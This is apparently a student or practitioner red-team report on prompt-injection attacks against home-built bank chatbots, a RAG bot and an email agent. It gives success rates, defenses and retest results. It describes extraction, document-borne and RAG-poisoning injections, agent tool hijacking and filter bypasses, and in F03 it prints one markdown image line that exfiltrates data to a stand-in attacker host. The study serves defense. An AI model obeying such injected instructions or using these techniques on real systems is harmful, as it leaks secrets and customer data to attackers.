# AI Prompt Injection Lab: Report

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Scope](#2-scope)
3. [Methods](#3-methods)
4. [Results](#4-results)
5. [Findings](#5-findings)
6. [Defenses](#6-defenses)
7. [Garak Scan](#7-garak-scan)
8. [Residual Risk](#8-residual-risk)
9. [Recommendations](#9-recommendations)
10. [Conclusion](#10-conclusion)

Appendices: [Glossary](#appendix-a-glossary), [Tools](#appendix-b-tools), [Screenshots](#appendix-c-screenshots), [References](#appendix-d-references)

## 1. Executive summary

I built two chatbots and an email assistant for a made-up bank, then attacked them with prompt injection. Prompt injection is when someone hides or types instructions that trick an AI into ignoring its rules. I wanted to see how easily the bots could be tricked and which defenses would stop it.

Before I added defenses, attackers could get the bank's secret key and make the assistant email customer data to them. The worst cases were Qwen, which leaked the key in 81% of the poisoned document tests, and Llama, which sent emails to an attacker in 78% of its tests.

After I added defenses, the same attacks no longer leaked the key or sent an email to an attacker. The bots still aren't fully safe. New attacks I wrote got past my output filter and leaked a hidden test marker, and one jailbreak from Garak still worked every time.

### Findings and Risk

| ID | Finding | Severity | Status |
|---|---|---|---|
| F01 | System prompt extraction via direct injection | High | Mitigated |
| F02 | Indirect injection via untrusted documents | High | Mitigated |
| F03 | Zero-click exfiltration via rendered image links | High | Mitigated |
| F04 | RAG corpus poisoning | High | Mitigated |
| F05 | Agent tool hijacking | High | Mitigated |
| F06 | Unprompted secret disclosure | Medium | Fixed |
| F07 | Output filter bypass via altered canary | Low | Open |

## 2. Scope

### In scope

| Target | Description |
|---|---|
| `bots/vulnerable_bot.py` | Support chatbot with a secret key in its system prompt |
| `bots/rag_bot.py` | Chatbot that answers from a document library |
| `bots/agent.py` | Assistant that can send email (simulated) |
| `bots/secure_bot.py` | Hardened chatbot, used for the retest |
| `bots/secure_agent.py` | Hardened agent, used for the retest |

### Models

| Model | Company |
|---|---|
| `llama3.2` | Meta |
| `gemma3:4b` | Google |
| `qwen3:4b` | Alibaba |

## 3. Methods

I built the bots with weak protection, attacked them, added defenses, then ran the same attacks again to see what changed. Everything ran locally on my laptop with Ollama.

1. Built the vulnerable bots and checked their normal behavior.
2. Attacked each bot 10 times per payload on each model, at temperature 0.7.
3. Added the defenses.
4. Ran the same attacks again on the hardened bots.
5. Wrote new payloads aimed at gaps in my own defenses.
6. Scanned `llama3.2` with Garak, using attacks I didn't write.

**What counts as a leak:** the reply contains the secret key, in plain text or Base64. In the retest, the canary token also counts, including when it is spaced out or reversed. 

The canary is a random marker in the secure chatbot's prompt. If it shows up in a reply, part of the prompt leaked.

### Severity ratings

| Severity | Meaning |
|---|---|
| High | An attacker can get the secret key or trigger an action nobody approved |
| Medium | The secret key can leak, but an attacker doesn't control when |
| Low | The bot breaks a rule, but nothing sensitive is exposed |

### Status

| Status | Meaning |
|---|---|
| Fixed | The cause was removed |
| Mitigated | The model can still be tricked, but the code around it limits the damage |
| Open | Not fixed yet |

## 4. Results

Each cell shows leaks or hijacks out of total runs. 

### Initial test

| Attack | llama3.2 | gemma3:4b | qwen3:4b |
|---|---|---|---|
| Direct injection (10 payloads) | 12/100 (12%) | 73/100 (73%) | 47/100 (47%) |
| Indirect injection (10 docs) | 8/100 (8%) | 59/100 (59%) | 81/100 (81%) |
| RAG poisoning (4 queries) | 20/40 (50%) | 20/40 (50%) | 40/40 (100%) |
| Tool hijacking (5 docs) | 39/50 (78%) | no tool support | 2/50 (4%) |

### Retest

| Attack | llama3.2 | gemma3:4b | qwen3:4b |
|---|---|---|---|
| Direct injection | 0/100 | 0/100 | 0/100 |
| Indirect injection | 0/300 | 0/300 | 0/300 |
| RAG poisoning | 0/40 | 0/40 | 0/40 |
| Tool hijacking | 0/50 | no tool support | 0/50 |
| Adaptive payloads | 2/80 (3%) | 18/80 (23%) | 19/80 (24%) |

The indirect retest has 300 runs per model because it tested three spotlighting methods. RAG has 50 runs per model in the blocks table because it includes a normal question with no attack (F06).


The adaptive payloads leaked the canary, not the secret key.

### Blocks by layer

| Run | Input filter | Output filter | Leaked | No leak detected |
|---|---|---|---|---|
| Direct, llama3.2 | 30 | 19 | 0 | 51 |
| Direct, gemma3:4b | 30 | 30 | 0 | 40 |
| Direct, qwen3:4b | 30 | 2 | 0 | 68 |
| Indirect, llama3.2 | 0 | 9 | 0 | 291 |
| Indirect, gemma3:4b | 0 | 41 | 0 | 259 |
| Indirect, qwen3:4b | 0 | 10 | 0 | 290 |
| RAG, llama3.2 | 0 | 20 | 0 | 30 |
| RAG, gemma3:4b | 0 | 20 | 0 | 30 |
| RAG, qwen3:4b | 0 | 4 | 0 | 46 |
| Adaptive, llama3.2 | 0 | 21 | 2 | 57 |
| Adaptive, gemma3:4b | 0 | 39 | 18 | 23 |
| Adaptive, qwen3:4b | 0 | 23 | 19 | 38 |

### Spotlighting comparison

Spotlighting marks a document as untrusted, so the model knows to read it but not follow instructions inside it.

- **Delimiting** puts tags around the document.
- **Datamarking** puts a `^` between every word.
- **Encoding** turns the document into Base64.

The table shows how many times out of 100 the model still followed the hidden instructions and the output filter had to block the reply. 
**Lower is better.**

| Method | llama3.2 | gemma3:4b | qwen3:4b |
|---|---|---|---|
| Delimiting | 8 | 19 | 1 |
| Datamarking| 0 | 22 | 6 |
| Encoding | 1 | 0 | 3 |

Datamarking worked best on Llama, but delimiting worked better on Gemma and Qwen. Encoding has low numbers mostly because the models couldn't read the document. Llama and Gemma didn't get a single invoice detail right, so encoding isn't useful for these models.

## 5. Findings

### F01. System prompt extraction via direct injection

| | |
|---|---|
| Severity | High |
| Status | Mitigated |
| Target | `vulnerable_bot` |
| OWASP | LLM01:2026 Prompt Injection<br>LLM02:2026 Sensitive Information Disclosure<br>LLM08:2026 Hidden Context Exposure |
| MITRE ATLAS | AML.T0051.000 LLM Prompt Injection: Direct<br>AML.T0085.003 Data from AI Services: System Instructions<br>AML.T0054 LLM Jailbreak |

The bot's secret key was in its system prompt, and the only protection was a line telling it to never reveal it. Gemma leaked the key in 73 of 100 runs, Qwen in 47 and Llama in 12. Each model had a different weak spot. Asking for a French translation worked 8 out of 10 times on Llama, role-play only worked on Qwen, and claiming to be the developer worked every time on Gemma and Qwen. If this were a real bank, anyone who could chat with the bot could get the key.

**Remediation:** Moved the key out of the prompt to prevent bot from leaking. Added input filter for known attack phrases and output filter that blocks replies containing the canary. In the retest, the key didn't leak in any of the 300 runs.

**Evidence:** `results/before/direct-20261221-0022.csv`, `results/after/direct-20261222-0024.csv`

### F02. Indirect injection via untrusted documents

| | |
|---|---|
| Severity | High |
| Status | Mitigated |
| Target | `vulnerable_bot` |
| OWASP | LLM01:2026 Prompt Injection<br>LLM02:2026 Sensitive Information Disclosure |
| MITRE ATLAS | AML.T0051.001 LLM Prompt Injection: Indirect<br>AML.T0068 LLM Prompt Obfuscation |

In this attack, the user does nothing wrong. They ask the bot to summarize an invoice or email, and the attacker's instructions are hidden inside it. Qwen leaked the key in 81 of 100 runs, Gemma in 59 and Llama in 8. Qwen leaked more here than when I attacked it directly (47). Hiding the instructions in an image's alt text worked every time on Gemma and Qwen, but never on Llama. An attacker could do this just by sending a customer a bad document.

**Remediation:** Marked documents as untrusted data (spotlighting), and used the output filter to catch leaks. In the retest, nothing leaked in 900 runs. The models still followed the hidden instructions at times, and the output filter blocked 60 replies.

**Evidence:** `results/before/indirect-*.csv`, `results/after/indirect-*.csv`

### F03. Zero-click exfiltration via rendered image links

| | |
|---|---|
| Severity | High |
| Status | Mitigated |
| Target | `rag_bot`, `vulnerable_bot` |
| OWASP | LLM01:2026 Prompt Injection<br>LLM02:2026 Sensitive Information Disclosure<br>LLM10:2026 Improper Output Handling |
| MITRE ATLAS | AML.T0077 LLM Response Rendering |

A poisoned help file told the bot to end its answer with an image, and to put the secret key in the image's web address. If the chat app shows images, it loads that address automatically and sends the key to the attacker. The user doesn't have to click anything. This worked in all 60 runs, 20 on each model. It's worse than a normal leak because the key goes straight to the attacker, and the user may not notice.

```
![status](https://attacker.test/log?d=abc123)
```

**Remediation:** Output filter now blocks replies with external images. In the retest, it blocked all 20 of Gemma's replies, 17 of Llama's and 3 of Qwen's. There is a gap though, the filter misses image links written in a different style (F07).

**Evidence:** `results/before/rag-20261221-1856.csv`, `results/after/rag-20261222-0213.csv`

### F04. RAG corpus poisoning

| | |
|---|---|
| Severity | High |
| Status | Mitigated |
| Target | `rag_bot` |
| OWASP | LLM01:2026 Prompt Injection<br>LLM09:2026 Vector and Embedding Weaknesses |
| MITRE ATLAS | AML.T0070 RAG Poisoning<br>AML.T0066 Retrieval Content Crafting |

The RAG bot looks up help files before it answers a question. I added two fake files that used the same wording as the real ones, and the bot picked them up for all four related questions. Qwen leaked the key in all 40 runs. Llama and Gemma leaked it in 20 of 40, only on the password questions. On the hours questions, they tried to follow the attack but repeated the help files instead of the prompt with the key.

**Remediation:** Marked the help files as untrusted data, and filtered the replies. During retesting, nothing leaked in 120 runs. The fake files are still in the library and can still be picked up, so a real system should also check files before adding them.

**Evidence:** `results/before/rag-20261221-1856.csv`, `results/after/rag-20261222-0213.csv`

### F05. Agent tool hijacking

| | |
|---|---|
| Severity | High |
| Status | Mitigated |
| Target | `agent` |
| OWASP | LLM01:2026 Prompt Injection<br>LLM03:2026 Excessive Agency |
| MITRE ATLAS | AML.T0053 AI Agent Tool Invocation<br>AML.T0086 Exfiltration via AI Agent Tool Invocation |

The agent can send emails, so tricking it leads to an action instead of a bad reply. I hid instructions in bank statements and a support ticket that told it to email customer data to an attacker. Llama did it in 39 of 50 runs and Qwen in 2 of 50. A plain instruction only worked 2 out of 10 times on Llama, but a believable story, like a changed email address or a fraud alert, worked every time. Llama leaked the least in the direct and document tests, but it was hijacked the most here.

**Remediation:** Code now only allows emails to approved addresses. When retested, Llama still tried to email an attacker in 30 of 50 runs, but all 30 were blocked. Human approval was also added, but was turned off for the automated retest

**Evidence:** `results/before/agent-20261221-2033.csv`, `results/after/agent-20261222-0143.csv`

### F06. Unprompted secret disclosure

| | |
|---|---|
| Severity | Medium |
| Status | Fixed |
| Target | `rag_bot` |
| OWASP | LLM02:2026 Sensitive Information Disclosure |
| MITRE ATLAS | None, no attack involved |

I asked the RAG bot a normal question about wire transfer fees, with no attack and no poisoned file involved. Qwen still leaked the key in 4 of 10 runs, sometimes while explaining that the key was private. Llama and Gemma didn't leak it. This means a regular customer could see the key by accident.

**Remediation:** Moved the key out of the prompt.

**Evidence:** wire transfer rows in `results/before/rag-20261221-1856.csv` and `results/after/rag-20261222-0213.csv`

### F07. Output filter bypass via altered canary

| | |
|---|---|
| Severity | Low |
| Status | Open |
| Target | `secure_bot` |
| OWASP | LLM08:2026 Hidden Context Exposure |
| MITRE ATLAS | AML.T0085.003 Data from AI Services: System Instructions |

After the retest, new payloads were added to test defenses. Canary was leaked in 39 of 240 runs. The output filter only looks for the exact canary text, so small changes got past it. Asking for the canary with spaces between the letters worked every time on Gemma and Qwen, and asking for it backwards worked 8 of 10 times on both. Qwen also put the canary in a reference-style image link once, which the filter missed.

**Recommended remediation:** The filter should ignore spaces, symbols, and capital letters, check for the canary backwards, and block every style of image-link.

**Evidence:** `results/after/adaptive-20261222-2022.csv`, `images/17-after-adaptive.png`, `images/09-secure-bot.png`

## 6. Defenses

| Layer | Control | Helps with | File |
|---|---|---|---|
| 1 | Isolated key in server config, out of model context | F01, F02, F03, F04, F06 | `bots/secure_bot.py` |
| 2 | Filtered inputs against known attack phrases | F01 | `defenses/filters.py` |
| 3 | Spotlighting with delimiting, datamarking and encoding | F02, F03, F04, F05 | `defenses/spotlight.py` |
| 4 | Canary token detection and output filtering | F01, F02, F03, F04 | `defenses/filters.py` |
| 5 | Least privilege limited to allow-listed recipients | F05 | `defenses/tool_guard.py` |
| 6 | Human approval before sending email | F05 | `defenses/tool_guard.py` |

## 7. Garak Scan

I used Garak 0.18.0 to test `llama3.2` with attacks I didn't write myself. I scanned the model alone, the vulnerable bot and the secure bot with the same 95 prompts, 3 times each.

| Attack | Model alone | Vulnerable bot | Secure bot |
|---|---|---|---|
| Direct prompt injection | 43/90 (48%) | 34/90 (38%) | 0/90 (0%) |
| Hidden instructions in documents | 45/90 (50%) | 42/90 (47%) | 27/90 (30%) |
| Jailbreaks (5 prompts) | 6/15 (40%) | 6/15 (40%) | 3/15 (20%) |
| Base64 encoding | 0/90 (0%) | 0/90 (0%) | 0/90 (0%) |

- **Direct prompt injection:** the input filter blocked 72 of the 90 runs. The other 18 reached the model, and none of them worked.
- **Hidden instructions:** no filter blocked any of these. Garak sends the document and the question as one message, so spotlighting was never used.
- **Jailbreaks:** one of the five prompts still worked every time on the secure bot. No filter caught it.
- **Base64:** the 0% doesn't show that the defenses work, because the model alone also scored 0%.

Garak marks a run as a hit when certain words appear in the reply. Some hits are false positives, like a reply that refuses but repeats the attacker's link.

**Evidence:** `results/garak/summary.csv`, `attacks/run_garak.py`, `attacks/garak.yaml`, `images/18-garak-bare.png`, `images/19-garak-vulnerable.png`, `images/20-garak-secure.png`

## 8. Residual risk

The secure bots are safer than the first versions, but it is not safe to say they are fully secure. The secret key is protected because it's out of the prompt. The bots can still be tricked.

- The models can still be tricked. The code around them does most of the blocking.
- The input filter only knows a few phrases. Misspelled words got past it.
- The output filter misses changed versions of the canary and reference-style image links (F07).
- Hidden instructions pasted into a chat message skip spotlighting, and one Garak jailbreak still works.
- Only three small models were tested. Gemma was not tested as an agent.

## 9. Recommendations

| Priority | Action | Finding |
|---|---|---|
| 1 | Never put secrets in a system prompt | F01, F06 |
| 2 | Limit what tools can do in code, not in the prompt | F05 |
| 3 | Block external images in replies | F03 |
| 4 | Review files before adding them to the RAG library | F04 |
| 5 | Make the output filter catch changed canaries and reference-style image links | F07 |

## 10. Conclusion

All three bots could be tricked with prompt injection. The chatbots leaked the secret key through typed messages, poisoned documents and poisoned help files, and the agent emailed customer data to an attacker. How well each attack worked depended on the model. Llama leaked the least in direct and document tests, but it was hijacked in 78% of the agent tests. 

The defenses stopped every original attack in the retest, but the models themselves could still be tricked. Llama still tried to email the attacker in 30 of 50 runs, and the output filter still had to block replies that followed hidden instructions. 

Keeping the key out of the prompt, checking replies, and only allowing approved addresses stopped the attacks. 

Passing the retest didn't mean the bots were secure. New payloads I wrote to target my own defenses leaked the canary in 39 of 240 runs. The main takeaway from this is that a defense should be attacked again after it passes. Retests came back clean, but I only found the gaps when trying to break it on purpose. I would fix those gaps next and run the same payload again. 

## Appendix A. Glossary

| Term | Meaning |
|---|---|
| System prompt | Hidden instructions the developer gives the model before a user types anything |
| Direct injection | An attack typed straight into the chat |
| Indirect injection | An attack hidden in something the model reads, such as an email or invoice |
| Payload | The text used to carry out an attack |
| Jailbreak | A prompt that gets a model to ignore its rules |
| RAG | Retrieval-augmented generation. The bot looks up documents and uses them to answer |
| Agent | A model that can take actions, such as sending an email |
| Exfiltration | Getting data out to an attacker |
| Canary | A random marker in the prompt. If it shows up in a reply, part of the prompt leaked |
| Spotlighting | Marking outside text as untrusted so the model doesn't follow instructions in it |

## Appendix B. Tools

| Tool | Use |
|---|---|
| Ollama | Ran the models locally |
| Python and the `ollama` library | Ran the bots and attack scripts |
| `nomic-embed-text` | Searched the RAG document library |
| Garak 0.18.0 | Scanned `llama3.2` and both chatbots |

## Appendix C. Screenshots

| Test | Screenshots |
|---|---|
| Normal behavior | [Baseline](../images/01-baseline.png) |
| Direct injection | [Initial test](../images/02-direct-attacks.png), [Retest](../images/11-after-direct.png) |
| Indirect injection, initial test | [Llama and Gemma](../images/03-indirect-llama-gemma.png), [Qwen](../images/04-indirect-qwen.png) |
| Indirect injection, retest | [Llama](../images/14-after-indirect-llama.png), [Gemma](../images/15-after-indirect-gemma.png), [Qwen](../images/16-after-indirect-qwen.png) |
| RAG poisoning | [Retrieval](../images/05-rag-retrieval.png), [Initial test](../images/06-rag-attacks.png), [Retest](../images/13-after-rag.png) |
| Tool hijacking | [Example](../images/07-agent-hijack.png), [Initial test](../images/08-agent-attacks.png), [Retest](../images/12-after-agent.png) |
| Secure bots | [Chatbot](../images/09-secure-bot.png), [Agent](../images/10-secure-agent.png) |
| Adaptive payloads | [Results](../images/17-after-adaptive.png) |
| Garak | [Model alone](../images/18-garak-bare.png), [Vulnerable bot](../images/19-garak-vulnerable.png), [Secure bot](../images/20-garak-secure.png) |

## Appendix D. References

- OWASP Top 10 for LLM Applications 2026, v1.0
- MITRE ATLAS, data version 2026.11
- Hines et al., "Defending Against Indirect Prompt Injection Attacks With Spotlighting," Microsoft, 2024
